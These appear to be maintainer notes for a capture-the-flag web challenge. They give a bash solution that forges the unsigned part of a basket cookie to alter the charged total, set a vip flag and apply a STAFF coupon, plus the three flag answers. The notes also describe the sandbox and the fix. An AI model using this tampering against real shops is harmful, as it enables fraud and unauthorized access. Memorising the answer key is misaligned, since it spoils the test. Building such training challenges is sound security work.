# Maintainer notes

## Solution

``` bash
H='Authorization: Bearer lena'
c=$(curl -si -X POST -H "$H" -H 'Content-Type: application/json' -d '{"sku":"teapot"}' http://127.0.0.1:8080/basket/add | grep -i set-cookie | sed 's/.*basket=\([^;]*\).*/\1/')
ITEMS=$(echo "$c" | cut -d. -f1); SIG=$(echo "$c" | cut -d. -f2)
REST=$(printf '%s' '{"total":1,"coupon":"","vip":false}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -s -X POST -H "$H" -H "Cookie: basket=$ITEMS.$SIG.$REST" http://127.0.0.1:8080/checkout
REST2=$(printf '%s' '{"total":40,"coupon":"","vip":true}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -s -H "$H" -H "Cookie: basket=$ITEMS.$SIG.$REST2" http://127.0.0.1:8080/vault
REST3=$(printf '%s' '{"total":40,"coupon":"STAFF","vip":false}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -s -X POST -H "$H" -H "Cookie: basket=$ITEMS.$SIG.$REST3" http://127.0.0.1:8080/checkout
```

-   `price-check`: `HACKIN{e5f3a485d96cca4fcf0c5d3eba878c30}` in the answer to a checkout whose charged total differs from the items.
-   `vip-vault`: `HACKIN{51b96bee2c39ef5e738e7f7f6ef22d4b}` in `/vault`, once the vip flag is set.
-   `staff-coupon`: `HACKIN{4fc3996fcad4d1cad2822bfb927b95c5}` in the answer to a checkout with the coupon STAFF.

## Security note

The keys, codes, and tags are made up. The signing key is random at each start.
The check covers the items part only, which is the weakness. The service listens on
127.0.0.1 in the container, with a read-only root filesystem, no capabilities, and no
network route. The defensive partner `advanced-nodejs-signed-state-001` covers the repair:
a signature over the whole state, and no state taken from the client.
